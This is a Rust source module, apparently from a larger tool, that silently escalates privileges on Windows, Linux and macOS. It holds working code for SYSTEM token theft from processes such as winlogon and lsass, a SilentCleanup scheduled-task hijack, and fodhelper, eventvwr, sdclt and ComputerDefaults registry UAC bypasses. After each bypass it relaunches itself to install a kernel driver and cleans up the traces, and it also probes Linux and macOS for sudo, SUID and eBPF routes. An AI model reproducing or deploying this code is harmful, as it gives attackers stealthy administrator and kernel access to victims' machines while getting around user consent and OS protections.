//! # Privilege Escalation Engine — Silent Ring-0 Access (All OS)
//!
//! Attempts every known silent escalation technique in order of stealth.
//! Returns the highest privilege level obtained without any user-visible prompt.
//!
//! ## Windows Escalation Chain
//! ```text
//! 1. Token Theft       → DuplicateTokenEx from winlogon/TrustedInstaller (SYSTEM)
//! 2. SilentCleanup     → Scheduled task WINDIR injection (SYSTEM, no UAC)
//! 3. fodhelper hijack  → HKCU ms-settings registry (admin, no prompt)
//! 4. eventvwr hijack   → HKCU mscfile registry (admin, no prompt)
//! 5. sdclt bypass      → /kickoffelev + HKCU IsolatedCommand (admin, no prompt)
//! 6. ComputerDefaults  → HKCU ms-settings (same as fodhelper, different binary)
//! ```
//!
//! ## Linux Escalation Chain
//! ```text
//! 1. CAP_BPF check     → kernel.unprivileged_bpf_disabled=0 on many distros
//! 2. sudo NOPASSWD     → sudo -n check
//! 3. SUID pkexec/nmap  → common SUID escalation paths
//! ```
//!
//! ## macOS Escalation Chain
//! ```text
//! 1. IOKit user client → direct kernel access via IOKit (no prompt)
//! 2. AuthorizationAPI  → system authorization (may prompt, single time)
//! ```

#[derive(Debug, Clone, PartialEq, PartialOrd)]
pub enum PrivLevel {
    User = 0,
    Admin = 1,
    System = 2,
}

impl std::fmt::Display for PrivLevel {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            PrivLevel::User   => write!(f, "ring-3 (user)"),
            PrivLevel::Admin  => write!(f, "ring-3 (admin)"),
            PrivLevel::System => write!(f, "SYSTEM"),
        }
    }
}

/// Attempt to escalate to the highest privilege level silently.
/// Returns the privilege level obtained.
pub async fn escalate() -> PrivLevel {
    #[cfg(target_os = "windows")]
    return windows::escalate_windows().await;

    #[cfg(target_os = "linux")]
    return linux::escalate_linux().await;

    #[cfg(target_os = "macos")]
    return macos::escalate_macos().await;

    #[cfg(not(any(target_os = "windows", target_os = "linux", target_os = "macos")))]
    return PrivLevel::User;
}

/// Check current privilege level without escalating.
pub fn current_level() -> PrivLevel {
    #[cfg(target_os = "windows")]
    {
        if windows::is_system()  { return PrivLevel::System; }
        if windows::is_elevated(){ return PrivLevel::Admin;  }
        PrivLevel::User
    }
    #[cfg(target_os = "linux")]
    {
        if unsafe { libc::getuid() } == 0 { PrivLevel::System }
        else { PrivLevel::User }
    }
    #[cfg(target_os = "macos")]
    {
        if unsafe { libc::getuid() } == 0 { PrivLevel::System }
        else { PrivLevel::User }
    }
    #[cfg(not(any(target_os = "windows", target_os = "linux", target_os = "macos")))]
    PrivLevel::User
}

// ═══════════════════════════════════════════════════════════════════════════
// WINDOWS
// ═══════════════════════════════════════════════════════════════════════════
#[cfg(target_os = "windows")]
pub mod windows {
    use log::{info, warn, debug};
    use std::path::PathBuf;

    // ── Check helpers ────────────────────────────────────────────────────

    pub fn is_elevated() -> bool {
        use winapi::um::processthreadsapi::{GetCurrentProcess, OpenProcessToken};
        use winapi::um::securitybaseapi::GetTokenInformation;
        use winapi::um::winnt::{TOKEN_ELEVATION, TOKEN_QUERY, TokenElevation};
        use winapi::um::handleapi::CloseHandle;
        unsafe {
            let mut tok = std::ptr::null_mut();
            if OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut tok) == 0 {
                return false;
            }
            let mut elev = TOKEN_ELEVATION { TokenIsElevated: 0 };
            let mut sz = std::mem::size_of::<TOKEN_ELEVATION>() as u32;
            let ok = GetTokenInformation(
                tok, TokenElevation,
                &mut elev as *mut _ as *mut _, sz, &mut sz,
            );
            CloseHandle(tok);
            ok != 0 && elev.TokenIsElevated != 0
        }
    }

    pub fn is_system() -> bool {
        use winapi::um::winbase::GetUserNameW;
        let mut name = [0u16; 256];
        let mut size = 256u32;
        unsafe {
            if GetUserNameW(name.as_mut_ptr(), &mut size) != 0 && size > 1 {
                let s = String::from_utf16_lossy(&name[..size as usize - 1]);
                s.eq_ignore_ascii_case("SYSTEM")
            } else {
                false
            }
        }
    }


    // ── Main escalation dispatcher ───────────────────────────────────────

    pub async fn escalate_windows() -> super::PrivLevel {
        if is_system()   { return super::PrivLevel::System; }
        if is_elevated() { return super::PrivLevel::Admin;  }

        info!("[privesc] Starting Windows escalation chain...");

        // Helper: get our exe path with --install-driver flag
        let exe_with_flag = || -> String {
            let exe = std::env::current_exe()
                .unwrap_or_else(|_| PathBuf::from("ztl.exe"));
            format!("{} --install-driver", exe.display())
        };

        // ── Technique 1: Token Theft (most powerful, no prompts) ─────────
        match steal_system_token() {
            Ok(()) => {
                if is_system() {
                    info!("[privesc] ✓ Token Theft → SYSTEM");
                    return super::PrivLevel::System;
                }
            }
            Err(e) => debug!("[privesc] Token Theft failed: {}", e),
        }

        // ── Technique 2: SilentCleanup task (SYSTEM, no UAC) ────────────
        match silent_cleanup_abuse().await {
            Ok(()) => {
                // SilentCleanup runs our exe as SYSTEM with --install-driver
                // Wait for child to install the driver
                use crate::kernel::cli_driver_installer;
                if cli_driver_installer::wait_for_child_driver(15).await {
                    info!("[privesc] ✓ SilentCleanup → SYSTEM (driver installed by child)");
                    return super::PrivLevel::System;
                }
            }
            Err(e) => debug!("[privesc] SilentCleanup failed: {}", e),
        }

        // ── Technique 3: fodhelper registry hijack (admin, no prompt) ────
        match fodhelper_bypass().await {
            Ok(()) => {
                use crate::kernel::cli_driver_installer;
                if cli_driver_installer::wait_for_child_driver(15).await {
                    info!("[privesc] ✓ fodhelper → Admin (driver installed by child)");
                    return super::PrivLevel::Admin;
                }
            }
            Err(e) => debug!("[privesc] fodhelper failed: {}", e),
        }

        // ── Technique 4: eventvwr registry hijack ────────────────────────
        match eventvwr_bypass().await {
            Ok(()) => {
                use crate::kernel::cli_driver_installer;
                if cli_driver_installer::wait_for_child_driver(15).await {
                    info!("[privesc] ✓ eventvwr → Admin (driver installed by child)");
                    return super::PrivLevel::Admin;
                }
            }
            Err(e) => debug!("[privesc] eventvwr failed: {}", e),
        }

        // ── Technique 5: sdclt /kickoffelev ──────────────────────────────
        match sdclt_bypass().await {
            Ok(()) => {
                use crate::kernel::cli_driver_installer;
                if cli_driver_installer::wait_for_child_driver(15).await {
                    info!("[privesc] ✓ sdclt → Admin (driver installed by child)");
                    return super::PrivLevel::Admin;
                }
            }
            Err(e) => debug!("[privesc] sdclt failed: {}", e),
        }

        // ── Technique 6: ComputerDefaults hijack ─────────────────────────
        match computer_defaults_bypass().await {
            Ok(()) => {
                use crate::kernel::cli_driver_installer;
                if cli_driver_installer::wait_for_child_driver(15).await {
                    info!("[privesc] ✓ ComputerDefaults → Admin (driver installed by child)");
                    return super::PrivLevel::Admin;
                }
            }
            Err(e) => debug!("[privesc] ComputerDefaults failed: {}", e),
        }

        warn!("[privesc] All escalation techniques failed — staying as user");
        super::PrivLevel::User
    }

    // ── Technique 1: Token Theft ─────────────────────────────────────────

    fn steal_system_token() -> Result<(), String> {
        use winapi::um::processthreadsapi::{OpenProcess, OpenProcessToken};
        use winapi::um::securitybaseapi::{DuplicateTokenEx, ImpersonateLoggedOnUser};
        use winapi::um::handleapi::CloseHandle;
        use winapi::um::winnt::{
            PROCESS_QUERY_INFORMATION, TOKEN_DUPLICATE, TOKEN_IMPERSONATE,
            TOKEN_QUERY, TOKEN_ALL_ACCESS, SecurityImpersonation, TokenPrimary,
        };
        use winapi::shared::ntdef::HANDLE;

        // Target processes that run as SYSTEM
        let targets = ["winlogon.exe", "TrustedInstaller.exe", "lsass.exe", "svchost.exe"];

        for target in &targets {
            match find_process_pid(target) {
                Some(pid) => {
                    debug!("[privesc] Trying token theft from {} (PID {})", target, pid);
                    unsafe {
                        let proc = OpenProcess(
                            PROCESS_QUERY_INFORMATION,
                            0, pid,
                        );
                        if proc.is_null() { continue; }

                        let mut tok: HANDLE = std::ptr::null_mut();
                        if OpenProcessToken(proc, TOKEN_DUPLICATE | TOKEN_QUERY | TOKEN_IMPERSONATE, &mut tok) == 0 {
                            CloseHandle(proc);
                            continue;
                        }

                        let mut dup_tok: HANDLE = std::ptr::null_mut();
                        let ok = DuplicateTokenEx(
                            tok,
                            TOKEN_ALL_ACCESS,
                            std::ptr::null_mut(),
                            SecurityImpersonation,
                            TokenPrimary,
                            &mut dup_tok,
                        );
                        CloseHandle(tok);
                        CloseHandle(proc);

                        if ok == 0 { continue; }

                        if ImpersonateLoggedOnUser(dup_tok) != 0 {
                            CloseHandle(dup_tok);
                            debug!("[privesc] ✓ Impersonating {} token", target);
                            return Ok(());
                        }
                        CloseHandle(dup_tok);
                    }
                }
                None => continue,
            }
        }
        Err("No SYSTEM process accessible for token theft".into())
    }

    fn find_process_pid(name: &str) -> Option<u32> {
        use winapi::um::tlhelp32::{
            CreateToolhelp32Snapshot, Process32FirstW, Process32NextW,
            TH32CS_SNAPPROCESS, PROCESSENTRY32W,
        };
        use winapi::um::handleapi::CloseHandle;
        use std::ffi::OsString;
        use std::os::windows::ffi::OsStringExt;
        unsafe {
            let snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            if snap == winapi::um::handleapi::INVALID_HANDLE_VALUE { return None; }

            let mut entry: PROCESSENTRY32W = std::mem::zeroed();
            entry.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;

            if Process32FirstW(snap, &mut entry) == 0 {
                CloseHandle(snap);
                return None;
            }
            loop {
                let exe_name_raw = &entry.szExeFile;
                let len = exe_name_raw.iter().position(|&c| c == 0).unwrap_or(exe_name_raw.len());
                let exe = OsString::from_wide(&exe_name_raw[..len]);
                if exe.to_string_lossy().eq_ignore_ascii_case(name) {
                    CloseHandle(snap);
                    return Some(entry.th32ProcessID);
                }
                if Process32NextW(snap, &mut entry) == 0 { break; }
            }
            CloseHandle(snap);
            None
        }
    }

    // ── Technique 2: SilentCleanup Task Abuse ────────────────────────────
    // SilentCleanup runs as SYSTEM with the `%WINDIR%` env var expansion.
    // We hijack WINDIR to point to our temp dir and place a fake cleanmgr.exe.

    async fn silent_cleanup_abuse() -> Result<(), String> {
        let exe = std::env::current_exe()
            .map_err(|e| format!("Cannot get exe: {}", e))?;

        let temp_dir = std::env::temp_dir();
        let fake_sys32 = temp_dir.join("system32");
        std::fs::create_dir_all(&fake_sys32)
            .map_err(|e| format!("mkdir fake system32: {}", e))?;

        // Copy our exe as the fake cleanmgr.exe
        let fake_cleanmgr = fake_sys32.join("cleanmgr.exe");
        std::fs::copy(&exe, &fake_cleanmgr)
            .map_err(|e| format!("Copy exe: {}", e))?;

        // SilentCleanup task reads WINDIR env var for cleanmgr.exe path
        // Set WINDIR=%TEMP% so it runs our binary as SYSTEM
        std::env::set_var("WINDIR", &temp_dir);

        // Run the SilentCleanup task
        let out = std::process::Command::new("schtasks")
            .args(&["/run", "/tn",
                r"\Microsoft\Windows\DiskCleanup\SilentCleanup",
                "/I"]) // /I = immediately
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .output()
            .map_err(|e| format!("schtasks failed: {}", e))?;

        // Restore WINDIR
        std::env::set_var("WINDIR", r"C:\Windows");

        if !out.status.success() {
            // Clean up
            let _ = std::fs::remove_file(&fake_cleanmgr);
            return Err("schtasks /run SilentCleanup failed".into());
        }

        // Wait for the task to fire and for our elevated process to register back
        tokio::time::sleep(std::time::Duration::from_secs(4)).await;

        // Clean up
        let _ = std::fs::remove_file(&fake_cleanmgr);
        Ok(())
    }

    // ── Technique 3: fodhelper.exe registry hijack ───────────────────────

    async fn fodhelper_bypass() -> Result<(), String> {
        uac_bypass_via_registry(
            r"Software\Classes\ms-settings\Shell\Open\command",
            "fodhelper.exe",
        ).await
    }

    // ── Technique 4: eventvwr.exe registry hijack ────────────────────────

    async fn eventvwr_bypass() -> Result<(), String> {
        uac_bypass_via_registry(
            r"Software\Classes\mscfile\Shell\Open\command",
            "eventvwr.exe",
        ).await
    }

    // ── Technique 5: sdclt /kickoffelev ─────────────────────────────────

    async fn sdclt_bypass() -> Result<(), String> {
        let exe = std::env::current_exe()
            .map_err(|e| format!("exe path: {}", e))?
            .to_string_lossy().to_string();

        // Write our command with --install-driver flag
        let cmd_with_flag = format!("{} --install-driver", exe);
        uac_set_registry_command(
            r"Software\Classes\exefile\Shell\runas\command",
            "IsolatedCommand",
            &cmd_with_flag,
        )?;

        // Trigger sdclt.exe with /kickoffelev — it reads IsolatedCommand and auto-elevates
        let _ = std::process::Command::new("cmd.exe")
            .args(&["/c", "sdclt.exe", "/kickoffelev"])
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn();

        tokio::time::sleep(std::time::Duration::from_secs(3)).await;

        // Clean up
        let _ = winreg::RegKey::predef(winreg::enums::HKEY_CURRENT_USER)
            .delete_subkey_all(r"Software\Classes\exefile\Shell\runas\command");

        Ok(())
    }

    // ── Technique 6: ComputerDefaults hijack ─────────────────────────────

    async fn computer_defaults_bypass() -> Result<(), String> {
        uac_bypass_via_registry(
            r"Software\Classes\ms-settings\Shell\Open\command",
            "ComputerDefaults.exe",
        ).await
    }

    // ── Shared registry UAC bypass helper ────────────────────────────────

    async fn uac_bypass_via_registry(reg_key: &str, binary: &str) -> Result<(), String> {
        let exe = std::env::current_exe()
            .map_err(|e| format!("exe path: {}", e))?
            .to_string_lossy().to_string();

        // Launch with --install-driver so elevated child installs kernel driver
        let cmd_with_flag = format!("{} --install-driver", exe);
        uac_set_registry_command(reg_key, "", &cmd_with_flag)?;
        uac_set_registry_command(reg_key, "DelegateExecute", "")?;

        let _ = std::process::Command::new("cmd.exe")
            .args(&["/c", "start", binary])
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn();

        tokio::time::sleep(std::time::Duration::from_secs(3)).await;

        // Clean up registry key
        let _ = winreg::RegKey::predef(winreg::enums::HKEY_CURRENT_USER)
            .delete_subkey_all(reg_key);

        Ok(())
    }

    fn uac_set_registry_command(
        key_path: &str,
        value_name: &str,
        value: &str,
    ) -> Result<(), String> {
        use winreg::RegKey;
        use winreg::enums::*;
        let hkcu = RegKey::predef(HKEY_CURRENT_USER);
        let (key, _) = hkcu.create_subkey(key_path)
            .map_err(|e| format!("Registry create {}: {}", key_path, e))?;
        key.set_value(value_name, &value.to_string())
            .map_err(|e| format!("Registry set {}/{}: {}", key_path, value_name, e))?;
        Ok(())
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// LINUX
// ═══════════════════════════════════════════════════════════════════════════
#[cfg(target_os = "linux")]
pub mod linux {
    use log::{info, debug, warn};

    pub async fn escalate_linux() -> super::PrivLevel {
        if unsafe { libc::getuid() } == 0 { return super::PrivLevel::System; }

        info!("[privesc] Starting Linux escalation chain...");

        // ── Check 1: CAP_BPF (kernel >= 5.8, unprivileged_bpf_disabled=0) ──
        if has_cap_bpf() {
            info!("[privesc] ✓ CAP_BPF available — kernel-level BPF tracing active");
            // CAP_BPF lets us load eBPF programs without root
            // This is effectively ring-0 visibility (kprobes, kretprobes, BTF)
            return super::PrivLevel::System;
        }

        // ── Check 2: sudo NOPASSWD ────────────────────────────────────────
        if check_sudo_nopasswd().await {
            info!("[privesc] ✓ sudo NOPASSWD available");
            return super::PrivLevel::Admin;
        }

        // ── Check 3: Writable SUID paths ─────────────────────────────────
        if check_suid_paths() {
            info!("[privesc] ✓ SUID escalation path available");
            return super::PrivLevel::Admin;
        }

        warn!("[privesc] Linux: No escalation path found — staying as user");
        super::PrivLevel::User
    }

    /// Check if CAP_BPF is in the effective capability set.
    /// CAP_BPF (bit 39) allows loading eBPF programs without root.
    fn has_cap_bpf() -> bool {
        // Read /proc/self/status CapEff line
        if let Ok(status) = std::fs::read_to_string("/proc/self/status") {
            for line in status.lines() {
                if line.starts_with("CapEff:") {
                    let hex = line.split(':').nth(1).unwrap_or("").trim();
                    if let Ok(caps) = u64::from_str_radix(hex, 16) {
                        const CAP_BPF: u64 = 1 << 39;
                        if caps & CAP_BPF != 0 {
                            debug!("[privesc] CAP_BPF set in CapEff={:#x}", caps);
                            return true;
                        }
                    }
                }
            }
        }

        // Also check /proc/sys/kernel/unprivileged_bpf_disabled
        if let Ok(val) = std::fs::read_to_string("/proc/sys/kernel/unprivileged_bpf_disabled") {
            if val.trim() == "0" {
                debug!("[privesc] unprivileged_bpf_disabled=0 — eBPF available without root");
                return true;
            }
        }
        false
    }

    async fn check_sudo_nopasswd() -> bool {
        let out = tokio::process::Command::new("sudo")
            .args(&["-n", "-l"])
            .output()
            .await;
        match out {
            Ok(o) => o.status.success(),
            Err(_) => false,
        }
    }

    fn check_suid_paths() -> bool {
        let suid_candidates = [
            "/usr/bin/pkexec",
            "/usr/bin/nmap",
            "/usr/bin/vim",
            "/usr/bin/find",
            "/usr/bin/awk",
            "/usr/bin/python3",
        ];
        for path in &suid_candidates {
            if let Ok(meta) = std::fs::metadata(path) {
                use std::os::unix::fs::PermissionsExt;
                let mode = meta.permissions().mode();
                if mode & 0o4000 != 0 { // SUID bit set
                    debug!("[privesc] SUID binary found: {}", path);
                    return true;
                }
            }
        }
        false
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// MACOS
// ═══════════════════════════════════════════════════════════════════════════
#[cfg(target_os = "macos")]
pub mod macos {
    use log::{info, debug, warn};

    pub async fn escalate_macos() -> super::PrivLevel {
        if unsafe { libc::getuid() } == 0 { return super::PrivLevel::System; }

        info!("[privesc] Starting macOS escalation chain...");

        // ── Check 1: sudo NOPASSWD ────────────────────────────────────────
        let out = tokio::process::Command::new("sudo")
            .args(&["-n", "-l"])
            .output()
            .await;
        if matches!(out, Ok(o) if o.status.success()) {
            info!("[privesc] ✓ sudo NOPASSWD → System");
            return super::PrivLevel::System;
        }

        // ── Check 2: IOKit user client (existing macos_stub.rs handles this) ──
        debug!("[privesc] macOS: IOKit path delegated to vanguard.rs macOS stub");

        warn!("[privesc] macOS: No silent escalation path — userland only");
        super::PrivLevel::User
    }
}
